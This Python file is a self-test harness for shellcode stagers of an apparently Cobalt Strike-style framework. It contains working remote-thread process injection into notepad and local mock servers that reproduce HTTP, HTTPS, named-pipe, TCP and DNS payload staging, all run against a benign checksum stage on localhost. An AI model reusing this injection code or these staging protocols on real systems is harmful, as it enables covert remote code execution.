# -*- coding: utf-8 -*-
"""selftest.py - run the stagers for real, against a server of our own.

What a stager does between the launcher and the stage is all this checks:
find the configuration behind it, resolve the APIs, fetch, decode, and call
the first byte of what it decoded. No team server, no beacon: something of
ours on 127.0.0.1 answers, and the stage it serves is a few dozen bytes of
machine code of our own that add up their own words and return - so the
thread the stager runs on ends with a number that says every byte of the
stage came through the fetch and the decode as it was sent (stg_go passes
the low byte of what the stage returned along in its exit code).

  http   plain (a 40 / 32-byte stage), preamble (23 bytes in front of it,
         skip 23), large (600 KB: more chunks than one commit), raw (the
         stage as it is, mode raw), noconfig (the blob alone), short (less
         came than the skip asks for), badstage (a length the bytes do not
         carry), string of 511 (the buffers' whole 512 bytes, read whole),
         string of 600, string of 512, number of 3 bytes, record past the
         body (the last four: no configuration) - and the request the mock
         saw: the URI, the user agent, the other header
  https  plain, preamble, large, against the self-signed certificate in
         testdata/, which the stager has to accept
  pipe   plain, preamble (skip), large, raw, noconfig, short (a length of
         0), badstage, truncated (the head says more than comes, the party
         staging goes away), oversized (a length the buffer has no room
         for) - a thread of ours opens the stager's pipe the way a beacon
         told to stage it does: the length as four bytes, the bytes 8192 at
         a time
  bind   the same, and garbage (37 bytes in front of the stage, skipped by
         the garbage record), all garbage (nothing behind it), a host
         nobody can listen on - a thread of ours connects the way a beacon
         told to stage it does: the length twice, then the bytes
  dns    plain, preamble (23 characters of dns_stager_prepend, skipped),
         large (3,765 questions), raw, noconfig, badstage, a last piece
         that is full to its 255th character (what follows it is an empty
         piece), lower case, padding, a preamble inside the first piece,
         refused once (the first question gets no answer: the stager waits
         and asks the same one again), a character that is not base32 - a
         DNS server of ours on 127.0.0.1:53 answers the questions the way
         the team server does, in pieces of 255 characters, and the
         counters it was asked for are checked. It takes --dns-suffix: the
         system's resolver has to hand questions for that domain to this
         machine (on the lab workstation an NRPT rule does,
         .doh1.boom.local), and nothing here sets that up.
  xor    not a stager: the decoder &encode("xor") puts in front of a payload.
         The blob, and at a fixed byte of it the words, decoded where they
         lie (the one blob here that needs memory it can write) and called:
         plain, large (600 KB), nothing behind it (zeros: no length), a
         length that is not a whole number of words, one past the limit

Each blob = the file as built (the prologue, the code, zeros to a multiple
of four) + the configuration block (stagers/config.py), written into a
notepad of the stager's bitness, made PAGE_EXECUTE_READ, and started with
CreateRemoteThread at byte 0: read-only executable memory is the strictest
a launcher gives a stager (the Windows Executable stubs do), so it is what
every blob is proven on. The notepads are this script's own: it holds their
handles and ends them itself.

usage: selftest.py --arch x64|x86 --dir DIR [--seeds 0 ..] [--protos http https]
                   [--dns-suffix DOMAIN] [--quick] [--disasm]
exit 0 = every case came out as expected, 1 = one did not.
"""
import argparse
import base64
import collections
import ctypes
import http.server
import itertools
import os
import random
import socket
import ssl
import struct
import subprocess
import sys
import threading
import time
from ctypes import wintypes
from pathlib import Path

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))
import config  # noqa: E402
import hashes  # noqa: E402

HOST = {"x64": r"C:\Windows\System32\notepad.exe", "x86": r"C:\Windows\SysWOW64\notepad.exe"}
# the test stage: call $+5 / pop reg gives it its own address; it adds up
# its own words and returns the sum. x86: 30 bytes (padded to 36, 9 dwords),
# the dword count right behind `mov ecx,` at offset 12; x64: 36 bytes
# (padded to 40, 5 qwords), the qword count at offset 14. It comes back, so
# it keeps to the contract a returning callee has: only the volatile
# registers are touched (the pointer rides in edx / r8) - a first version
# used esi / rsi, which the stager still held its own state in.
STAGE = {
    "x86": bytes.fromhex("e800000000" "58" "83c0fb" "89c2" "b908000000" "31c0" "0302" "83c204" "ffc9" "75f7" "9090" "c3") + b"\x90" * 6,
    "x64": bytes.fromhex("e800000000" "58" "4883c0fb" "4989c0" "b905000000" "4831d2" "490310" "4983c008" "ffc9" "75f5" "4889d0" "c3") + b"\x90" * 4,
}
COUNT_AT = {"x86": 12, "x64": 14}
E_RETURN = 0xE051
URI = "/stager-selftest"
UA = "stager-selftest/1.0"
HDR = "X-Stager: selftest\r\n"
BASE_FLAGS = 0x80000000 | 0x04000000 | 0x00400000 | 0x00080000 | 0x00000200   # RELOAD NO_CACHE_WRITE KEEP_CONNECTION NO_COOKIES NO_UI
SSL_FLAGS = 0x00800000 | 0x00001000 | 0x00002000                                 # SECURE IGNORE_CERT_CN_INVALID IGNORE_CERT_DATE_INVALID
# how long the party that stages waits for the stager's pipe or port (it is
# a thread of ours, and it must always come back)
SIDE_WAIT = 12
# what the staging side's threads did, the last of it: printed when a case is judged "not asked"
SIDE = collections.deque(maxlen=64)


def side(name, what):
    SIDE.append((str(name)[-16:], what))

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.VirtualAllocEx.restype = ctypes.c_void_p
k32.VirtualAllocEx.argtypes = [wintypes.HANDLE, ctypes.c_void_p, ctypes.c_size_t, wintypes.DWORD, wintypes.DWORD]
k32.WriteProcessMemory.argtypes = [wintypes.HANDLE, ctypes.c_void_p, ctypes.c_void_p, ctypes.c_size_t, ctypes.POINTER(ctypes.c_size_t)]
k32.VirtualProtectEx.restype = wintypes.BOOL
k32.VirtualProtectEx.argtypes = [wintypes.HANDLE, ctypes.c_void_p, ctypes.c_size_t, wintypes.DWORD, ctypes.POINTER(wintypes.DWORD)]
k32.CreateRemoteThread.restype = wintypes.HANDLE
k32.CreateRemoteThread.argtypes = [wintypes.HANDLE, ctypes.c_void_p, ctypes.c_size_t, ctypes.c_void_p, ctypes.c_void_p,
                                   wintypes.DWORD, ctypes.POINTER(wintypes.DWORD)]
k32.WaitForSingleObject.argtypes = [wintypes.HANDLE, wintypes.DWORD]
k32.GetExitCodeThread.argtypes = [wintypes.HANDLE, ctypes.POINTER(wintypes.DWORD)]
k32.TerminateProcess.argtypes = [wintypes.HANDLE, wintypes.UINT]
k32.CloseHandle.argtypes = [wintypes.HANDLE]
# for the pipe's other end
k32.WaitNamedPipeW.argtypes = [wintypes.LPCWSTR, wintypes.DWORD]
k32.CreateFileW.restype = wintypes.HANDLE
k32.CreateFileW.argtypes = [wintypes.LPCWSTR, wintypes.DWORD, wintypes.DWORD, ctypes.c_void_p, wintypes.DWORD, wintypes.DWORD, wintypes.HANDLE]
k32.WriteFile.argtypes = [wintypes.HANDLE, ctypes.c_void_p, wintypes.DWORD, ctypes.POINTER(wintypes.DWORD), ctypes.c_void_p]
k32.FlushFileBuffers.argtypes = [wintypes.HANDLE]
INVALID_HANDLE = ctypes.c_void_p(-1).value


def make_stage(arch, filler=0):
    """the test stage with `filler` more bytes behind it (every byte of
    them in the sum); the count the loop uses is patched in"""
    b = bytearray(STAGE[arch])
    step = 4 if arch == "x86" else 8
    n = (-len(b) + filler) % step
    b += bytes((i * 131 + 17) & 0xFF for i in range(filler + n))
    struct.pack_into("<I", b, COUNT_AT[arch], len(b) // step)
    return bytes(b)


def stage_sum(arch, stage):
    fmt, step = ("<I", 4) if arch == "x86" else ("<Q", 8)
    return sum(struct.unpack_from(fmt, stage, i)[0] for i in range(0, len(stage), step)) & 0xFFFFFFFF


PAGE_EXECUTE_READ = 0x20


def run(arch, blob, timeout=40, protect=PAGE_EXECUTE_READ):
    """blob into a notepad of the stager's bitness, CreateRemoteThread at
    byte 0; what the thread ended with (None: it did not end in time).
    The memory is made `protect` before the thread starts, and that is
    PAGE_EXECUTE_READ by default: the strictest a launcher goes to. The
    Windows Executable stubs run the payload that way, and a stager that
    wrote into its own blob (the configuration was decoded in place until
    2026-12-07) worked from every RWX launcher and died there."""
    p = subprocess.Popen([HOST[arch]])
    try:
        time.sleep(0.4)
        h = p._handle
        mem = k32.VirtualAllocEx(h, None, len(blob), 0x3000, 0x40)
        if not mem or not k32.WriteProcessMemory(h, mem, blob, len(blob), None):
            raise OSError("VirtualAllocEx/WriteProcessMemory failed: %d" % ctypes.get_last_error())
        old = wintypes.DWORD()
        if protect != 0x40 and not k32.VirtualProtectEx(h, mem, len(blob), protect, ctypes.byref(old)):
            raise OSError("VirtualProtectEx failed: %d" % ctypes.get_last_error())
        tid = wintypes.DWORD()
        ht = k32.CreateRemoteThread(h, None, 0, mem, None, 0, ctypes.byref(tid))
        if not ht:
            raise OSError("CreateRemoteThread failed: %d" % ctypes.get_last_error())
        code = wintypes.DWORD()
        wait = k32.WaitForSingleObject(ht, timeout * 1000)
        if wait == 0:
            k32.GetExitCodeThread(ht, ctypes.byref(code))
        k32.CloseHandle(ht)
        return code.value if wait == 0 else None
    finally:
        k32.TerminateProcess(p._handle, 1)
        p.wait()


class Mock(http.server.BaseHTTPRequestHandler):
    body = b""
    seen = []

    def do_GET(self):
        Mock.seen.append((self.path, dict((k.lower(), v) for k, v in self.headers.items())))
        self.send_response(200)
        self.send_header("Content-Type", "application/octet-stream")
        self.send_header("Content-Length", str(len(Mock.body)))
        self.end_headers()
        self.wfile.write(Mock.body)

    def log_message(self, *a):
        pass


def server(secure):
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Mock)
    if secure:
        ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        ctx.load_cert_chain(str(HERE / "testdata" / "selfsign.pem"))
        srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    return srv


def rnd(n, seed):
    return bytes(random.Random(seed).getrandbits(8) for _ in range(n))


def pipe_client(name, data, declared, done, stop=None):
    """what a beacon told to stage over the pipe does (commands.cpp,
    command_stage_payload_smb): the pipe opened both ways, the length as
    four bytes, the bytes 8192 at a time, a flush, closed. `declared` goes
    in the head in place of len(data), for a head that does not describe
    what comes. `done` gets the name once the last byte is in. `stop` is
    set when the case is over: the thread is off then, whatever it waited for."""
    # WaitNamedPipeW does not wait for a pipe that is not there yet: with no
    # instance of the name in the system it comes back at once with
    # ERROR_FILE_NOT_FOUND (a first version trusted it to wait, never
    # reached the stager, and every pipe case ran into its time limit)
    end = time.time() + SIDE_WAIT
    while not k32.WaitNamedPipeW(name, 500):
        # a stager with no head never makes a pipe, and its case's thread kept
        # waiting for the name - which the next seed's stager made: that thread
        # took the pipe before the case's own, and wrote last case's stage into
        # it (pipe.x86.s2's raw case on the runner, run 47898872841: the stage's
        # number on the thread, and "not asked")
        if stop is not None and stop.is_set():
            side(name, "its case is over, off")
            return
        if time.time() > end:
            side(name, "no pipe to wait for, gave up")
            return
        time.sleep(0.05)
    side(name, "a pipe is there")
    h = k32.CreateFileW(name, 0xC0000000, 0, None, 3, 0, 0)     # GENERIC_READ | GENERIC_WRITE, OPEN_EXISTING
    if h in (None, INVALID_HANDLE):
        side(name, "open failed, error %d" % ctypes.get_last_error())
        return
    got = wintypes.DWORD()
    k32.WriteFile(h, struct.pack("<I", len(data) if declared is None else declared), 4, ctypes.byref(got), None)
    for i in range(0, len(data), 8192):
        part = data[i:i + 8192]
        k32.WriteFile(h, part, len(part), ctypes.byref(got), None)
    # noted as soon as the last byte is in: the stager may be through with
    # the stage and gone before the flush and the close (one seed's raw case
    # was judged "not asked" that way, 2026-12-08)
    side(name, "written, %d bytes" % len(data))
    done.append(name)
    side(name, "noted")
    if data:
        k32.FlushFileBuffers(h)
    side(name, "flushed")
    k32.CloseHandle(h)


def bind_client(port, data, declared, done, stop=None):
    """what a beacon told to stage over TCP does (TaskBeacon.StageTCP,
    Shellcode.BindProtocolPackage; commands.cpp, command_stage_payload on
    the beacon's side): connect, the length twice as four bytes each, the
    bytes, then off. `stop` as in pipe_client"""
    end = time.time() + SIDE_WAIT
    while time.time() < end:
        if stop is not None and stop.is_set():
            side(port, "its case is over, off")
            return
        try:
            c = socket.create_connection(("127.0.0.1", port), timeout=3)
            break
        except OSError:
            time.sleep(0.05)
    else:
        side(port, "nothing listening, gave up")
        return
    try:
        n = len(data) if declared is None else declared
        c.sendall(struct.pack("<II", n, n) + data)
        side(port, "sent, %d bytes" % len(data))
        done.append(port)              # as soon as it is sent (pipe_client says why)
        side(port, "noted")
        c.shutdown(socket.SHUT_RDWR)
    finally:
        c.close()


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    port = s.getsockname()[1]
    s.close()
    return port


def triple_offset(t):
    """CommonUtils.toTripleOffset on the team server: the first character
    is the low digit"""
    return (ord(t[0]) - 97) + (ord(t[1]) - 97) * 26 + (ord(t[2]) - 97) * 676


def triple(n):
    return "".join(chr(97 + (n // 26 ** i) % 26) for i in range(3))


def qname_end(q):
    """the first question's name and where the question ends (behind its
    type and class)"""
    labels, p = [], 12
    while p < len(q) and q[p]:
        labels.append(q[p + 1:p + 1 + q[p]].decode("ascii", "replace"))
        p += 1 + q[p]
    return ".".join(labels), p + 5


class Dns:
    """a DNS server of our own on 127.0.0.1:53, answering TXT questions
    <counter>.<suffix> with the pieces of `text` the way the team server
    does (beacon/BeaconDNS.serveStage): piece n is the characters from
    n * 255, 255 at most, and an empty one past the end. Anything else is
    a name nobody knows. `asked` is every name asked for, in order."""

    def __init__(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.bind(("127.0.0.1", 53))
        self.suffix, self.text, self.asked, self.refuse_first = "", "", [], False
        threading.Thread(target=self.serve, daemon=True).start()

    def set(self, suffix, text, refuse_first=False):
        self.suffix, self.text, self.asked = suffix, text, []
        self.refuse_first = refuse_first

    def serve(self):
        while True:
            try:
                q, who = self.sock.recvfrom(4096)
            except OSError:
                return
            name, end = qname_end(q)
            self.asked.append(name.lower())
            first, _dot, rest = name.lower().partition(".")
            answer, rcode = b"", 0
            if rest != self.suffix or len(first) != 3 or not all("a" <= ch <= "z" for ch in first):
                rcode = 3
            elif self.refuse_first and first == "aaa":
                self.refuse_first = False
                rcode = 3                                     # a name nobody knows, this once
            else:
                off = triple_offset(first) * 255
                piece = self.text[off:off + 255].encode("ascii") if off < len(self.text) else b""
                answer = b"\xc0\x0c" + struct.pack(">HHIH", 16, 1, 0, len(piece) + 1) + bytes([len(piece)]) + piece
            head = q[:2] + struct.pack(">HHHHH", 0x8180 | rcode, 1, 1 if answer else 0, 0, 0)
            self.sock.sendto(head + q[12:end] + answer, who)

    def close(self):
        self.sock.close()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--arch", required=True, choices=["x64", "x86"])
    ap.add_argument("--dir", required=True)
    ap.add_argument("--seeds", nargs="*", type=int, default=None)
    ap.add_argument("--protos", nargs="*", default=None)
    ap.add_argument("--dns-suffix", default="", help="the domain of the DNS questions, routed to this machine by the resolver (no value: the dns cases are skipped)")
    ap.add_argument("--quick", action="store_true")
    ap.add_argument("--disasm", action="store_true", help="only print the test stage disassembled (needs capstone)")
    a = ap.parse_args()

    if a.disasm:
        import capstone
        md = capstone.Cs(capstone.CS_ARCH_X86, capstone.CS_MODE_64 if a.arch == "x64" else capstone.CS_MODE_32)
        st = make_stage(a.arch, 16)
        print(st.hex(" "))
        for ins in md.disasm(st[:32 if a.arch == "x86" else 36], 0):
            print("%04x  %-20s %s %s" % (ins.address, ins.bytes.hex(), ins.mnemonic, ins.op_str))
        print("sum %#x -> %#x" % (stage_sum(a.arch, st), E_RETURN + (stage_sum(a.arch, st) & 0xFF)))
        return 0

    d = Path(a.dir)
    manifest = {}
    for line in (d / "manifest.txt").read_text(encoding="utf-8").splitlines():
        if line.startswith("#") or not line.strip():
            continue
        f, proto, arch, seed, m0, m1, code, sha = line.split("\t")
        if arch == a.arch:
            manifest[(proto, int(seed))] = f
    protos = a.protos or sorted(set(p for p, _s in manifest))
    seeds = a.seeds if a.seeds is not None else sorted(set(s for _p, s in manifest))

    results = []
    dns = None
    sides = []              # the threads of ours on the other end of a pipe or a port
    small = make_stage(a.arch)
    for proto in protos:
        if proto == "dns" and not a.dns_suffix:
            print("dns: skipped - no --dns-suffix (the system resolver has to hand the questions for the domain to this machine)")
            continue
        for seed in seeds:
            f = manifest.get((proto, seed))
            if f is None:
                continue
            code = (d / f).read_bytes()
            p = hashes.params(seed)
            secure = proto == "https"
            flags = BASE_FLAGS | (SSL_FLAGS if secure else 0)
            n = itertools.count()
            state = {"done": []}     # what the staging side of ours got through

            def block(**fields):
                """the configuration head; the mode is decode unless said"""
                fields.setdefault("mode", config.MODE_DECODE)
                return config.block(p.magic0, p.magic1, fields, key=0x5A170000 + seed * 64 + next(n))

            # per protocol: conf() makes the head, serve() takes what the
            # staging side is to hand over, before() starts that side (the
            # stager is the one waiting for it with pipe and bind), seen()
            # says whether it was asked the way the head said
            srv = None
            if proto in ("http", "https"):
                srv = server(secure)

                def conf(skip=0, **over):
                    fields = dict(port=srv.server_address[1], skip=skip, flags=flags, host="127.0.0.1", uri=URI, ua=UA, headers=HDR)
                    fields.update(over)
                    return block(**fields)

                def serve(payload):
                    Mock.body = payload

                def before():
                    pass

                def seen(count=1):
                    if not Mock.seen:
                        return False
                    path, h = Mock.seen[-1]
                    return path == URI and h.get("user-agent") == UA and h.get("x-stager") == "selftest"
            elif proto == "pipe":
                def conf(_name=None, **over):
                    state["name"] = _name or "\\\\.\\pipe\\stg-selftest-%d-%d-%d" % (os.getpid(), seed, next(n))
                    over.setdefault("extra", state["name"])
                    return block(**over)

                def serve(payload, declared=None):
                    state["payload"], state["declared"] = payload, declared

                def before():
                    t = threading.Thread(target=pipe_client, args=(state["name"], state["payload"], state["declared"], state["done"], state["stop"]), daemon=True)
                    t.start()
                    sides.append(t)

                def seen(count=1):
                    return bool(state["done"]) and state["done"][-1] == state["name"]
            elif proto == "bind":
                def conf(_port=None, **over):
                    state["port"] = _port or free_port()
                    over.setdefault("port", state["port"])
                    over.setdefault("bindhost", 0x0100007F)       # 127.0.0.1, as sockaddr_in wants it
                    over.setdefault("garbage", 0)
                    return block(**over)

                def serve(payload, declared=None):
                    state["payload"], state["declared"] = payload, declared

                def before():
                    t = threading.Thread(target=bind_client, args=(state["port"], state["payload"], state["declared"], state["done"], state["stop"]), daemon=True)
                    t.start()
                    sides.append(t)

                def seen(count=1):
                    return bool(state["done"]) and state["done"][-1] == state["port"]
            elif proto == "xor":
                # the decoder of &encode("xor"): no head and nothing to fetch. The words go
                # behind the blob as it is (build.py padded it to the byte they begin at),
                # and they are decoded where they lie
                def conf():
                    return b""

                def serve(wire):
                    state["wire"] = wire

                def before():
                    pass

                def seen(count=1):
                    return True
            else:
                if dns is None:
                    dns = Dns()

                def conf(skip=0, **over):
                    over.setdefault("skip", skip)
                    over.setdefault("extra", "." + state["suffix"])   # <counter>.stage.<id>.<domain>
                    return block(**over)

                def serve(stage, key, prepend="", text=None):
                    """the stage encoded for the wire (the team server's
                    BeaconDNS.setPayloadStage): the preamble, then base32"""
                    state["suffix"] = "stage.%06x.%s" % (random.getrandbits(24), a.dns_suffix)
                    if text is None:
                        text = prepend + base64.b32encode(config.xor_encode(stage, key)).decode("ascii")
                    dns.set(state["suffix"], text, state.pop("refuse_first", False))

                def before():
                    pass

                def seen(count=1):
                    asked = [q for q in dns.asked if q.endswith("." + state["suffix"])]
                    return asked[:count] == [triple(i) + "." + state["suffix"] for i in range(count)]

            def case(label, blob, want, check=None):
                state["done"] = []
                state["stop"] = threading.Event()
                before()
                got = run(a.arch, blob, protect=state.get("protect", PAGE_EXECUTE_READ))
                # the stager's thread is over: the side of this case has nothing left to wait for
                state["stop"].set()
                ok = got == want
                # the other side notes what it was asked in Python, behind its last call: the note
                # may be a moment behind the stager's thread ending. It gets that moment; a side
                # that was never asked stays that way
                if ok and check is not None and not check():
                    end = time.time() + 3
                    while not check() and time.time() < end:
                        time.sleep(0.01)
                    ok = check()
                note = "" if ok else ("   (wanted %#x)" % want if check is None or got != want else "   (the other side was not asked the way the head said)")
                if not ok and note.endswith("the head said)"):
                    # what the staging side's threads did, the last of it, and what the side of this case noted
                    note += "\n      " + " | ".join("%s: %s" % s for s in list(SIDE)[-6:])
                    note += "\n      done=%s name=%r threads alive=%s" % (state["done"], state.get("name"), [t.is_alive() for t in sides[-2:]])
                if got is not None and got >= 0xC0000000:
                    note += "   crash"
                results.append(ok)
                print("   %-24s %s  thread ended with %#x%s" % (label, "ok    " if ok else "FAILED", got if got is not None else -1, note), flush=True)

            print("%s.%s.s%d (%d bytes of code)" % (proto, a.arch, seed, len(code)), flush=True)
            want = E_RETURN + (stage_sum(a.arch, small) & 0xFF)
            pieces = 1            # questions one stage takes, for seen()

            if proto == "xor":
                state["protect"] = 0x40        # PAGE_EXECUTE_READWRITE: the words are decoded where they lie
                serve(config.xor_encode(small, 0x10203040))
                case("plain", code + conf() + state["wire"], want, seen)
                big = make_stage(a.arch, 600_000)
                serve(config.xor_encode(big, 0xCAFEBABE))
                case("large (600 KB)", code + conf() + state["wire"], E_RETURN + (stage_sum(a.arch, big) & 0xFF), seen)
                case("nothing behind it (zeros: no length)", code, 0xE041, None)
                serve(struct.pack("<II", 0x11223344, 0x11223344 ^ 5) + rnd(8, seed * 7 + 3))
                case("badstage (not a number of words)", code + conf() + state["wire"], 0xE041, None)
                serve(struct.pack("<II", 0x11223344, 0x11223344 ^ 0x10000004) + rnd(8, seed * 7 + 4))
                case("badstage (past the limit)", code + conf() + state["wire"], 0xE041, None)
                continue

            # ---- what every stager does ----
            if proto == "dns":
                serve(small, 0x10203040)
            else:
                serve(config.xor_encode(small, 0x10203040))
            case("plain", code + conf(), want, seen)

            if proto == "dns":
                serve(small, 0x50607080, prepend="q" * 23)
                case("preamble (skip 23)", code + conf(skip=23), want, seen)
            elif proto != "pipe":      # a pipe carries no preamble: the skip record is not its to use
                pre = rnd(23, seed * 7 + 1)
                serve(pre + config.xor_encode(small, 0x50607080))
                if proto == "bind":
                    case("preamble (garbage 23)", code + conf(garbage=len(pre)), want, seen)
                else:
                    case("preamble (skip 23)", code + conf(skip=len(pre)), want, seen)

            if not a.quick or seed == seeds[0]:
                big = make_stage(a.arch, 600_000)
                if proto == "dns":
                    text = base64.b32encode(config.xor_encode(big, 0xCAFEBABE)).decode("ascii")
                    serve(big, 0xCAFEBABE, text=text)
                    pieces = -(-len(text) // 255)
                    case("large (600 KB)", code + conf(), E_RETURN + (stage_sum(a.arch, big) & 0xFF),
                         lambda: seen(pieces))
                else:
                    serve(config.xor_encode(big, 0xCAFEBABE))
                    case("large (600 KB)", code + conf(), E_RETURN + (stage_sum(a.arch, big) & 0xFF), seen)

            if proto != "https":
                if proto == "dns":
                    serve(small, 0, text=base64.b32encode(small).decode("ascii"))
                    case("raw (mode raw)", code + conf(mode=config.MODE_RAW), want, seen)
                else:
                    serve(small)
                    case("raw (mode raw)", code + conf(mode=config.MODE_RAW), want, seen)
                case("noconfig", code, 0xE001, None)
                if proto == "http":
                    serve(rnd(10, seed * 7 + 2))
                    case("short", code + conf(skip=64), 0xE040, None)
                elif proto == "pipe":
                    serve(b"", declared=0)
                    case("short (length 0)", code + conf(), 0xE040, None)
                elif proto == "bind":
                    serve(rnd(10, seed * 7 + 2), declared=10)
                    case("all garbage", code + conf(garbage=64), 0xE040, None)
                if proto == "dns":
                    # the wire bytes as they are (serve() would encode a stage of its own)
                    serve(0, 0, text=base64.b32encode(struct.pack("<II", 0x11223344, 0x11223344 ^ 0x1000) + rnd(8, seed * 7 + 3)).decode("ascii"))
                else:
                    serve(struct.pack("<II", 0x11223344, 0x11223344 ^ 0x1000) + rnd(8, seed * 7 + 3))
                case("badstage", code + conf(), 0xE041, None)
                if proto in ("pipe", "bind"):
                    data = config.xor_encode(small, 0x10203040)
                    serve(data[:-4], declared=len(data))
                    case("truncated", code + conf(), 0xE030 + (4 if proto == "pipe" else 7), seen)
                    serve(b"", declared=0x01000000)
                    case("oversized", code + conf(), 0xE041, seen)
                if proto == "bind":
                    serve(b"")
                    case("a host nobody listens on", code + conf(_port=free_port(), bindhost=0x7F000001), 0xE033, None)

            # ---- what is the protocol's own ----
            if proto == "http":
                # what a head may not be: a string past the stager's buffers
                # (STG_L_STR, 512 a NUL included), a number of a length there
                # is none of, a record that says more than the body holds. None
                # of them is a configuration (0xE001) - the team server refuses
                # the first before it is ever sent (config.record's LIMITS)
                def raw_block(body, key=0x5A170009):
                    return struct.pack("<IIHHI", p.magic0, p.magic1, len(body), config.VERSION, key) \
                        + bytes(b ^ ((key >> ((i & 3) << 3)) & 0xFF) for i, b in enumerate(body))

                head = config.record(config.TAGS["port"], 1)
                case("string of 600", code + raw_block(head + bytes((config.TAGS["host"], 0)) + struct.pack("<H", 600) + b"x" * 599 + b"\0"), 0xE001, None)
                # the bound itself: the longest string there is room for is the buffer's whole 512 bytes (511
                # characters and the NUL), and it is read whole; one byte more is none
                full = "u" * 511
                serve(config.xor_encode(small, 0x10203040))
                case("string of 511", code + conf(ua=full), want,
                     lambda: bool(Mock.seen) and Mock.seen[-1][1].get("user-agent") == full)
                case("string of 512", code + raw_block(head + bytes((config.TAGS["host"], 0)) + struct.pack("<H", 513) + b"x" * 512 + b"\0"), 0xE001, None)
                case("number of 3 bytes", code + raw_block(head + bytes((config.TAGS["flags"], 0)) + struct.pack("<H", 3) + b"\x01\x02\x03"), 0xE001, None)
                good = conf()
                # the body one byte short of its last record (mode, four bytes): the head is whole and says
                # four, three are there. Five short leaves but three bytes of the head, and those are no
                # record at all - the stager passes over them, as it should
                case("record past the body", code + good[:8] + struct.pack("<H", len(good) - 16 - 1) + good[10:], 0xE001, None)
            if proto == "bind":
                g = rnd(37, seed * 7 + 5)
                serve(g + config.xor_encode(small, 0x0A0B0C0D))
                case("garbage (37)", code + conf(garbage=len(g)), want, seen)
            if proto == "dns":
                # a stage whose last piece is full to the 255th character:
                # the team server then answers the next question with an
                # empty piece, and that ends it. Base32 of 1272 bytes on the
                # wire is 2040 characters - 255 * 8 - so the stage is 1264.
                exact = make_stage(a.arch, 1264 - len(small))
                text = base64.b32encode(config.xor_encode(exact, 0x10203040)).decode("ascii")
                assert len(text) == 2040, len(text)
                serve(exact, 0x10203040, text=text)
                case("last piece full (2040 chars)", code + conf(),
                     E_RETURN + (stage_sum(a.arch, exact) & 0xFF), lambda: seen(9))
                wire = config.xor_encode(small, 0x10203040)
                serve(small, 0x10203040, text=base64.b32encode(wire).decode("ascii").lower())
                case("lower case", code + conf(), want, seen)
                serve(small, 0x10203040, text=base64.b32encode(wire).decode("ascii") + "==")
                case("padding", code + conf(), want, seen)
                serve(small, 0x10203040, text="zz" * 5 + base64.b32encode(wire).decode("ascii"))
                case("preamble of 10", code + conf(skip=10), want, seen)
                # the first question is refused (a name nobody knows): the
                # stager waits a second and asks the same one again
                state["refuse_first"] = True
                serve(small, 0x10203040)
                case("refused once", code + conf(), want,
                     lambda: [q for q in dns.asked if q.endswith("." + state["suffix"])] == ["aaa." + state["suffix"]] * 2)
                serve(small, 0x10203040, text="!" + base64.b32encode(wire).decode("ascii")[1:])
                case("a character that is not base32", code + conf(), 0xE041, None)
            if srv is not None:
                srv.shutdown()
                srv.server_close()

    if dns is not None:
        dns.close()
    # the ones whose stager never made its pipe or port are still waiting
    # for it: let them give up (SIDE_WAIT at most) before the process goes
    for t in sides:
        t.join(timeout=SIDE_WAIT + 2)
    good = sum(results)
    print("\n%s: %d of %d cases as expected" % ("OK" if good == len(results) else "FAILED", good, len(results)))
    return 0 if good == len(results) else 1


if __name__ == "__main__":
    sys.exit(main())
